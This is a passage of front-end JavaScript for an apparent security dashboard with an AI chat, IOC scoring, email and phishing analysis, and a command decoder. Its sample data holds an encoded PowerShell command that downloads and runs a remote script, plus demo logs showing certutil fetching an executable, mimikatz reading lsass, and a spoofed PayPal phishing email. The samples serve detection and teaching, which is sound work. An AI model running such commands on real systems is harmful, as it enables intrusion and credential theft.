      const typing = h("div", { class: "msg ai typing", attrs: { "aria-label": "Assistant is typing" } }, h("i"), h("i"), h("i"));
      log.append(typing); log.scrollTop = log.scrollHeight;
      try {
        const r = await api("/api/chat", { method: "POST", json: alertId ? { alert_id: Number(alertId), message: text } : { message: text } });
        history.push({ role: "assistant", content: r.reply });
        const bubble = draw({ role: "assistant", content: "" });
        typing.replaceWith(bubble);
        await typeText(bubble, r.reply, 320);
      } catch (e) {
        typing.replaceWith(h("div", { class: "msg ai", text: e.message }));
      } finally { busy = false; send.disabled = false; log.scrollTop = log.scrollHeight; ta.focus(); }
    }
    send.addEventListener("click", submit);
    ta.addEventListener("keydown", e => { if (e.key === "Enter" && !e.shiftKey) { e.preventDefault(); submit(); } });
    ta.addEventListener("input", () => { ta.style.height = ""; ta.style.height = Math.min(140, ta.scrollHeight) + "px"; });

    const card = h("div", { class: "card chat" },
      mode === "compact" ? h("div", { class: "card-h" }, h("h4", { text: "Ask about this incident" })) : null,
      log, !canAI() ? h("div", { class: "suggest" }, h("button", { class: "btn btn-signal btn-sm", type: "button", text: "Sign in to chat with the AI", onclick: openLogin })) : null, sug,
      h("div", { class: "composer" }, ta, send));
    if (mode === "compact") log.style.maxHeight = "340px";
    return card;
  }

  function chatView() {
    return h("div", { class: "view chat-full" },
      h("div", { class: "view-head" }, h("div", null, h("h3", { text: "AI assistant" }), h("p", { text: "General security questions. To ask about a specific incident, open it from Alerts." }))),
      chatCard(null, "full"));
  }

  // ------------------------------------------------------------------ IOC
  function iocView() {
    let type = "ip";
    const examples = { ip: "185.201.10.50", url: "https://secure-paypa1-login.com", hash: "44d88612fea8a8f36de82e1278abb02f", file: "C:\\Users\\user\\AppData\\Local\\OpenAI\\wininet.dll" };
    const input = h("input", { type: "text", maxLength: 2048, spellcheck: false, autocomplete: "off", placeholder: "e.g. " + examples.ip, attrs: { "aria-label": "Indicator value" } });
    const out = h("div");
    const seg = h("div", { class: "seg", attrs: { role: "group", "aria-label": "Indicator type" } }, ...[["ip", "IP address"], ["url", "URL"], ["hash", "File hash"], ["file", "File / path"]].map(([v, l]) =>
      h("button", { type: "button", text: l, attrs: { "aria-pressed": String(v === type) }, onclick: e => {
        type = v; $$("button", seg).forEach(b => b.setAttribute("aria-pressed", String(b === e.currentTarget)));
        input.placeholder = "e.g. " + examples[v]; out.replaceChildren(); input.focus();
      } })));
    const btn = h("button", { class: "btn btn-signal", type: "submit", text: "Analyze" });
    const form = h("form", { class: "card ioc-form", novalidate: true }, seg, h("div", { class: "ioc-input" }, input, btn));
    form.addEventListener("submit", async e => {
      e.preventDefault();
      const value = input.value.trim();
      if (!value) { input.focus(); return; }
      btn.disabled = true; btn.replaceChildren(h("span", { class: "spin" }), "Checking");
      try { out.replaceChildren(iocResult(await api("/api/ioc/analyze", { method: "POST", json: { value, type } }))); }
      catch (err) { toast(err.message, "err"); }
      finally { btn.disabled = false; btn.textContent = "Analyze"; }
    });
    return h("div", { class: "view" },
      h("div", { class: "view-head" }, h("div", null, h("h3", { text: "IOC analyzer" }), h("p", { text: "Score an IP address, URL, file hash or file path against threat intel and phishing heuristics." }))),
      form, out);
  }

  function iocResult(r) {
    const score = Math.max(0, Math.min(100, Number(r.risk_score) || 0));
    const v = r.verdict || "";
    const color = /Malicious|High Risk|Phishing/.test(v) ? "var(--crit)" : /Suspicious/.test(v) ? "var(--med)" : v === "Invalid" ? "var(--dim)" : "var(--ok)";
    const arcLen = Math.PI * 62;
    const g = svg("svg", { class: "gauge", viewBox: "0 0 160 100", role: "img", "aria-label": `Risk score ${score} of 100` });
    g.append(svg("path", { d: "M18 88 A62 62 0 0 1 142 88", stroke: "var(--harbor)" }));
    const val = svg("path", { class: "val", d: "M18 88 A62 62 0 0 1 142 88", stroke: color, "stroke-dasharray": arcLen, "stroke-dashoffset": arcLen });
    const num = svg("text", { x: 80, y: 86 }, "0");
    g.append(val, num);
    requestAnimationFrame(() => requestAnimationFrame(() => val.setAttribute("stroke-dashoffset", String(arcLen * (1 - score / 100)))));
    countUp(num, score, 1100);
    const title = h("h4", { text: r.verdict }); title.style.color = color;
    const details = Object.entries(r.details || {}).flatMap(([k, v]) =>
      (v && typeof v === "object") ? Object.entries(v).map(([k2, v2]) => [`${k} ${k2}`, v2]) : [[k, v]]);
    return h("div", { class: "card ioc-result" }, g, h("div", null,
      title, h("div", { class: "val-str", text: r.value }),
      h("ul", null, (r.reasons || []).map(x => h("li", { text: x }))),
      details.length ? h("div", { class: "kv" }, details.map(([k, v]) => h("span", null, h("b", { text: humanize(k) }), String(v)))) : null));
  }

  // ------------------------------------------------------- analysis tools
  const PHISH_EXAMPLE = `From: "PayPal Security" <support@paypa1-alerts.xyz>
Reply-To: help.desk@gmail.com
Subject: Urgent: your account will be suspended, verify your password
Authentication-Results: mx.example.com; spf=fail; dkim=none; dmarc=fail
Received: from [185.201.10.50] by mx.example.com
Content-Type: text/html

<html><body>Final notice! Your account will be locked. <a href="http://paypa1-alerts.xyz/login">https://www.paypal.com/verify</a> Act now to confirm your account.</body></html>`;
  const DECODE_EXAMPLE = "powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8ANAA1AC4AMQA1ADUALgAyADAANQAuADIAMwAzAC8AcABhAHkAbABvAGEAZAAuAHAAcwAxACcAKQA=";

  function toolView(o) {
    const ta = h("textarea", { class: "tool-input", rows: 10, maxLength: o.max, spellcheck: false, placeholder: o.placeholder, attrs: { "aria-label": o.title } });
    const out = h("div");
    const needsLogin = () => o.ai && !canAI();
    const btn = h("button", { class: "btn btn-signal", type: "submit", text: needsLogin() ? "Sign in to explain" : o.button });
    const ex = h("button", { class: "btn btn-quiet btn-sm", type: "button", text: "Load example", onclick: () => { ta.value = o.example; ta.focus(); } });
    const clear = h("button", { class: "btn btn-quiet btn-sm", type: "button", text: "Clear", onclick: () => { ta.value = ""; out.replaceChildren(); ta.focus(); } });
    const form = h("form", { class: "card tool-form", novalidate: true }, ta,
      h("div", { class: "tool-actions" }, h("div", null, ex, clear), btn),
      h("p", { class: "status", text: o.note }));
    form.addEventListener("submit", async e => {
      e.preventDefault();
      if (needsLogin()) { openLogin(); return; }
      const text = ta.value.trim();
      if (!text) { ta.focus(); return; }
      btn.disabled = true; btn.replaceChildren(h("span", { class: "spin" }), o.busy);
      try { out.replaceChildren(o.render(await api(o.endpoint, { method: "POST", json: { text } }))); }
      catch (err) { toast(err.message, "err"); }
      finally { btn.disabled = false; btn.textContent = needsLogin() ? "Sign in to explain" : o.button; }
    });
    return h("div", { class: "view" },
      h("div", { class: "view-head" }, h("div", null, h("h3", { text: o.title }), h("p", { text: o.sub }))),
      form, out);
  }

  const section = (title, ...kids) => h("div", { class: "card tool-sec" }, h("h4", { text: title }), ...kids);
  const pillFor = (v) => h("span", { class: "pill " + (/Malicious|High Risk|Phishing/.test(v) ? "pill-bad" : /Suspicious/.test(v) ? "pill-warn" : "pill-ok"), text: v });
  const codeBlock = (t) => h("pre", { class: "codeblock", text: t });

  function emailView() {
    return toolView({
      title: "Email analyzer",
      sub: "Paste an email with its full headers to check the sender, SPF/DKIM/DMARC, links and attachments. Nothing is opened or sent anywhere.",
      placeholder: "Paste the raw email here (in Gmail: ⋮ > Show original; in Outlook: File > Properties > Internet headers)",
      example: PHISH_EXAMPLE, max: 200000, button: "Analyze email", busy: "Analyzing",
      note: "Headers give the best results. A body alone also works, with fewer checks.",
      endpoint: "/api/tools/email", render: emailResult,
    });
  }

  function emailResult(r) {
    const d = r.details || {};
    const auth = d.authentication || {};
    const kids = [iocResult({ value: r.value, verdict: r.verdict, risk_score: r.risk_score, reasons: r.reasons, details: {} })];
    kids.push(section("Sender and authentication",
      h("div", { class: "chips" }, ["spf", "dkim", "dmarc"].map(k => h("span", { class: "pill " + (auth[k] === "pass" ? "pill-ok" : (auth[k] === "none" || !auth[k]) ? "pill-na" : "pill-bad"), text: `${k.toUpperCase()}: ${auth[k] || "none"}` }))),
      h("div", { class: "kv" }, [["From", d.from], ["Reply-To", d.reply_to], ["Return-Path", d.return_path], ["Subject", d.subject], ["Mail hops", d.hops]]
        .filter(([, v]) => v !== undefined && v !== "" && v !== null).map(([k, v]) => h("span", null, h("b", { text: k }), String(v))))));
    if ((d.origin_ips || []).length) kids.push(section("Servers the mail passed through", h("div", { class: "chips" }, d.origin_ips.map(ip => h("span", { class: "pill pill-na", text: ip })))));
    if ((d.links || []).length) {
      kids.push(section(`Links found (${d.link_count})`, h("ul", { class: "tool-list" }, d.links.map(l =>
        h("li", null, pillFor(l.verdict), h("code", { text: l.url }), h("small", { text: (l.reasons || []).join(" · ") }))))));
    }
    if ((d.attachments || []).length) kids.push(section("Attachments", h("ul", { class: "tool-list" }, d.attachments.map(a => h("li", null, h("code", { text: a.filename }), h("small", { text: a.content_type }))))));
    return h("div", null, ...kids);
  }

  function decodeView() {
    return toolView({
      title: "Command decoder",
      sub: "Paste an obfuscated command or script. Defynex peels off Base64, PowerShell -EncodedCommand, hex and other layers and shows what it really does. Nothing is ever run.",
      placeholder: "e.g. powershell.exe -NoP -W Hidden -Enc SQBFAFgAIAAo…",
      example: DECODE_EXAMPLE, max: 200000, button: "Decode", busy: "Decoding",
      note: "Safe to use on malware samples: the text is only decoded, never executed.",
      endpoint: "/api/tools/decode", render: decodeResult,
    });
  }

  function decodeResult(r) {
    const reasons = (r.findings || []).map(f => `${f.title}${f.mitre ? " (" + f.mitre + ")" : ""}`);
    const kids = [iocResult({ value: r.decoded ? `${r.layers.length} layer${r.layers.length === 1 ? "" : "s"} decoded` : "No encoding found", verdict: r.verdict, risk_score: r.risk_score, reasons: reasons.length ? reasons : ["No known malicious patterns found."], details: {} })];
    if ((r.layers || []).length) {
      kids.push(section("Decoding steps", ...r.layers.map((l, i) => h("div", { class: "layer" }, h("b", { text: `Step ${i + 1}: ${l.kind}` }), codeBlock(l.output)))));
    }
    kids.push(section(r.decoded ? "Final decoded command" : "Command (unchanged)", codeBlock(r.final || "")));
    if ((r.findings || []).length) {
      kids.push(section("What it does (MITRE ATT&CK)", h("ul", { class: "tool-list" }, r.findings.map(f =>
        h("li", null, h("b", { text: f.title }), f.mitre ? h("code", { text: f.mitre + " " + (f.technique || "") }) : null, f.match ? h("small", { text: "matched: " + f.match }) : null)))));
    }
    if ((r.iocs || []).length) {
      kids.push(section("Indicators found", h("ul", { class: "tool-list" }, r.iocs.map(i => h("li", null, pillFor(i.verdict), h("code", { text: i.value }), h("small", { text: i.type.toUpperCase() + " · risk " + i.risk_score }))))));
    }
    return h("div", null, ...kids);
  }

  function phishView() {
    return toolView({
      title: "AI phishing explainer",
      sub: "Not sure if a message is a scam? Paste it and get a plain-language answer and what to do next.",
      placeholder: "Paste the suspicious email, SMS or chat message here",
      example: PHISH_EXAMPLE, max: 8000, button: "Explain this message", busy: "Thinking", ai: true,
      note: "Free with an account. Your message is analysed for this answer only; it is not saved.",
      endpoint: "/api/tools/phishing-explain", render: phishResult,
    });
  }

  function phishResult(r) {
    const tag = h("span", { class: "tag", text: r.ai_generated ? "AI explanation" : "Automatic explanation" });
    return h("div", null,
      iocResult({ value: r.value, verdict: r.verdict, risk_score: r.risk_score, reasons: r.reasons, details: {} }),
      section("In plain words", tag, h("p", { class: "explain", text: r.explanation })),
      section("What to do", h("ol", { class: "tool-list" }, (r.what_to_do || []).map(x => h("li", { text: x })))));
  }

  // ------------------------------------------------- hero: attack-chain board
  function heroBoard() {
    const root = $("#board-svg");
    if (!root) return;
    const tactics = [["Initial", "access"], ["Execution"], ["Persistence"], ["Defense", "evasion"], ["Credential", "access"], ["Command", "& control"]];
    const colX = i => 58 + i * 97;
    const steps = [
      { t: 0, at: "09:11:40", log: "mail-gw  invoice.pdf.exe delivered to j.alvarez, opened" },
      { t: 1, at: "09:14:12", log: "sysmon:1 powershell.exe -EncodedCommand JABzAD0ATgBl…" },
      { t: 5, at: "09:15:03", log: "sysmon:1 certutil -urlcache http://45.155.205.233/update.exe" },
      { t: 2, at: "09:16:22", log: "sysmon:13 HKCU\\…\\CurrentVersion\\Run\\Updater set" },
      { t: 3, at: "09:17:05", log: "edr      Defender real-time protection disabled" },
      { t: 4, at: "09:19:31", log: "sysmon:10 mimikatz.exe opened handle to lsass.exe" },
      { t: 5, at: "09:21:48", log: "sysmon:3 outbound 185.201.10.50:443 from update.exe" },
    ];
    const nodeY = i => 92 + i * 31;

    root.append(svg("defs", {}, svg("linearGradient", { id: "fadeL", x1: 0, x2: 0, y1: 0, y2: 1 },
      svg("stop", { offset: "0", "stop-color": "#11243A", "stop-opacity": "1" }), svg("stop", { offset: "1", "stop-color": "#11243A", "stop-opacity": "0" }))));
    tactics.forEach((words, i) => {
      root.append(svg("line", { class: "col-line", x1: colX(i), x2: colX(i), y1: 62, y2: 316 }));
      const tx = svg("text", { class: "col-label", x: colX(i), y: 34, "text-anchor": "middle" });
      words.forEach((w, j) => tx.append(svg("tspan", { x: colX(i), dy: j ? 13 : 0 }, w)));
      root.append(tx);
    });
    const chain = svg("path", { class: "chain", d: "" });
    root.append(chain);
    const nodes = svg("g"); root.append(nodes);
    // log panel
    root.append(svg("rect", { x: 16, y: 340, width: 568, height: 136, rx: 12, fill: "#0C1A2B", stroke: "#1B3350" }));
    const logs = svg("g"); root.append(logs);
    const verdict = svg("g", { class: "verdict", opacity: 0 });
    verdict.append(svg("rect", { x: 300, y: 252, width: 270, height: 70, rx: 12, "stroke-width": 1.5 }),
      svg("circle", { cx: 322, cy: 276, r: 5, fill: "#FF5A6E" }),
      svg("text", { x: 336, y: 281 }, "Critical · Credential dumping"),
      svg("text", { class: "sub", x: 318, y: 305 }, "7 events · 7 techniques · 1 host"));
    root.append(verdict);

    let timers = [], running = false, cycle = 0;
    const clear = () => { timers.forEach(clearTimeout); timers = []; };
    const later = (ms, fn) => timers.push(setTimeout(fn, ms));

    function drawLogs(upto) {
      logs.replaceChildren();
      const shown = steps.slice(Math.max(0, upto - 4), upto);
      shown.forEach((s, k) => {
        const y = 366 + k * 28;
        const t = svg("text", { class: "logline", x: 32, y }, s.at + "  " + s.log);
        if (k === shown.length - 1) t.setAttribute("fill", "#E9F0F7");
        else t.setAttribute("opacity", String(0.45 + k * 0.15));
        logs.append(t);
      });
    }
    function pathTo(n) {
      return steps.slice(0, n).map((s, i) => `${i ? "L" : "M"}${colX(s.t)} ${nodeY(i)}`).join(" ");
    }
    function finalState() {
      nodes.replaceChildren(...steps.map((s, i) => svg("circle", { class: "node", cx: colX(s.t), cy: nodeY(i), r: 6, fill: i === 5 ? "#FF5A6E" : "#2FD4B5" })));
      chain.setAttribute("d", pathTo(steps.length));
      drawLogs(steps.length);
      verdict.setAttribute("opacity", 1);
    }
    function play() {
      clear(); cycle++;
      nodes.replaceChildren(); chain.setAttribute("d", ""); logs.replaceChildren(); verdict.setAttribute("opacity", 0);
      chain.style.transition = "none"; verdict.style.transition = "opacity .6s";
      steps.forEach((s, i) => later(500 + i * 900, () => {
        drawLogs(i + 1);
        const c = svg("circle", { class: "node", cx: colX(s.t), cy: nodeY(i), r: 0, fill: i === 5 ? "#FF5A6E" : "#2FD4B5" });
        const halo = svg("circle", { cx: colX(s.t), cy: nodeY(i), r: 6, fill: "none", stroke: i === 5 ? "#FF5A6E" : "#2FD4B5", "stroke-width": 1.5, opacity: 0.9 });
        nodes.append(halo, c);
        requestAnimationFrame(() => { c.setAttribute("r", 6); });
        halo.animate([{ r: 6, opacity: 0.9 }, { r: 22, opacity: 0 }], { duration: 900, easing: "ease-out" }).onfinish = () => halo.remove();
        if (i > 0) {
          chain.setAttribute("d", pathTo(i + 1));
          const len = chain.getTotalLength(), prev = (() => { const p = svg("path", { d: pathTo(i) }); root.append(p); const l = p.getTotalLength(); p.remove(); return l; })();
          chain.animate([{ strokeDasharray: `${prev} ${len}` }, { strokeDasharray: `${len} ${len}` }], { duration: 600, easing: "cubic-bezier(.2,.8,.2,1)", fill: "forwards" });
        }
      }));
      later(500 + steps.length * 900 + 200, () => {
        verdict.setAttribute("opacity", 1);
        verdict.animate([{ transform: "translateY(8px)", opacity: 0 }, { transform: "none", opacity: 1 }], { duration: 600, easing: "cubic-bezier(.2,.8,.2,1)" });
      });
      later(500 + steps.length * 900 + 4200, () => { if (running) play(); });
    }

    if (reduceMotion || !("IntersectionObserver" in window)) { finalState(); return; }
    new IntersectionObserver(([en]) => {
      if (en.isIntersecting && !running && !document.hidden) { running = true; play(); }
      else if (!en.isIntersecting && running) { running = false; clear(); finalState(); }
    }, { threshold: 0.25 }).observe($("#board"));
    document.addEventListener("visibilitychange", () => { if (document.hidden) { running = false; clear(); finalState(); } });
  }

  // ----------------------------------------------------------------- boot
  function chrome() {
    $("#year").textContent = String(new Date().getFullYear());
    const bar = $("#topbar");
    const onScroll = () => bar.classList.toggle("scrolled", window.scrollY > 8);
    window.addEventListener("scroll", onScroll, { passive: true }); onScroll();
    const reveals = $$(".reveal");
    if (reduceMotion || !("IntersectionObserver" in window)) reveals.forEach(r => r.classList.add("in"));
    else {
      const io = new IntersectionObserver(es => es.forEach(e => { if (e.isIntersecting) { e.target.classList.add("in"); io.unobserve(e.target); } }), { threshold: 0.08 });
      reveals.forEach(r => io.observe(r));
    }
  }

  let poller = null, booted = false;
  async function boot() {
    if (!booted) { booted = true; chrome(); heroBoard(); }
    go("overview");
    try {
      const s = await api("/api/auth/session");
      state.ready = true;
      setSession(s);
      if (location.hash.startsWith("#auth=")) {
        const ok = location.hash === "#auth=ok";
        history.replaceState(null, "", location.pathname + location.search);
        toast(ok ? "Signed in with Google." : "Google sign-in failed. Please try again.", ok ? undefined : "err");
      }
      if (!s.authenticated) { await refreshData(); render(); }
    } catch (e) { stage.replaceChildren(h("div", { class: "gate view" }, h("div", { class: "gate-inner" }, h("h3", { text: "The API isn't reachable" }), h("p", { text: e.message }), h("button", { class: "btn btn-line", type: "button", text: "Try again", onclick: boot })))); }
    // Quiet background refresh while the tab is visible.
    if (poller) return;
    poller = setInterval(async () => {
      if (document.hidden || !canRead()) return;
      const before = state.summary?.total;
      await refreshData();
      if (state.view === "overview" && state.summary?.total !== before) render();
    }, 30000);
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", boot); else boot();
})();
